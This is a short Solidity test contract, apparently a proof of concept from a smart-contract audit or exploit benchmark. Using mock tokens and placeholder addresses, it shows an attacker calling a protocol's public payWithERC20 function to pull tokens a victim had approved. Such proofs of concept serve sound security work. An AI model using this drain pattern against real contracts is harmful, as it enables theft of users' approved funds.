// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_277_L01_r1 is ExhibitHarness {
    address victim = address(0xBEEF);
    address attacker = address(0xBAD);

    function _setupVictimApproval() private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        // Victim approves the protocol (normal setup for createAgentWithToken)
        _setupVictimApproval();

        // Register watched accounts BEFORE funds move
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        uint256 victimBefore = mockToken.balanceOf(victim);

        // Attacker calls public payWithERC20, pulling victim's approved tokens to attacker
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);

        uint256 victimAfter = mockToken.balanceOf(victim);
        uint256 attackerAfter = mockToken.balanceOf(attacker);

        assertEq(victimBefore - victimAfter, 100e18, "victim funds not drained");
        assertEq(attackerAfter, 100e18, "attacker did not gain");
    }
}
